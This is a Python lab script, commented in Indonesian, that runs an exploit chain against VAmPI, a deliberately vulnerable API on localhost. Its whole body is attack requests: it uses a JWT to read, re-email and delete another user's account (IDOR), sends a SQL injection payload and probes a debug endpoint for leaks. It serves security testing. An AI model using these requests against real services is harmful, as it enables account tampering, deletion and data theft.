# -*- coding: utf-8 -*-
"""Verifikasi bug VAmPI + chain (register->login->JWT->IDOR) reliable. Port 5000."""
import requests, json, time
B = "http://localhost:5000"
S = requests.Session(); S.headers.update({"User-Agent": "lab-test"})

def pj(name, r):
    try: body = r.json()
    except Exception: body = r.text[:120]
    print(name, r.status_code, json.dumps(body)[:160] if isinstance(body, (dict, list)) else body)

# 0) struktur
r = S.get(B + "/"); pj("root", r)
# 1) create db (VAmPI butuh init)
r = S.get(B + "/createdb"); pj("createdb", r)
# 2) daftar users (debug endpoint VAmPI)
r = S.get(B + "/users/v1"); pj("users/v1", r)
# 3) register user baru
import random
uname = "p6_%d" % random.randint(1000, 9999)
r = S.post(B + "/users/v1/register", json={"username": uname, "password": "Passw0rd!1", "email": uname + "@t.local"})
pj("register", r)
# 4) login -> dapat JWT
r = S.post(B + "/users/v1/login", json={"username": uname, "password": "Passw0rd!1"})
pj("login", r)
tok = None
try: tok = r.json().get("auth_token")
except Exception: pass
print("TOKEN:", (tok[:50] + "...") if tok else None)

# 5) CHAIN: pakai token buat akses data user LAIN (IDOR/broken auth)
if tok:
    H = {"Authorization": "Bearer " + tok}
    # ambil daftar user, coba akses user lain
    r = S.get(B + "/users/v1/admin", headers=H); pj("as-admin?", r)
    r = S.get(B + "/users/v1/name1", headers=H); pj("other-user name1", r)
    # 6) mass-assignment / broken function: update email user lain
    r = S.put(B + "/users/v1/name1/email", headers=H, json={"email": "pwned@evil.local"}); pj("update-other-email", r)
    # 7) delete user lain (broken object level auth)
    r = S.delete(B + "/users/v1/name1", headers=H); pj("delete-other", r)

# 8) SQLi di endpoint lookup
r = S.get(B + "/users/v1/" + requests.utils.quote("' OR '1'='1")); pj("sqli-lookup", r)
# 9) unauthenticated debug endpoint (info leak)
r = S.get(B + "/users/v1/_debug"); pj("debug-leak", r)
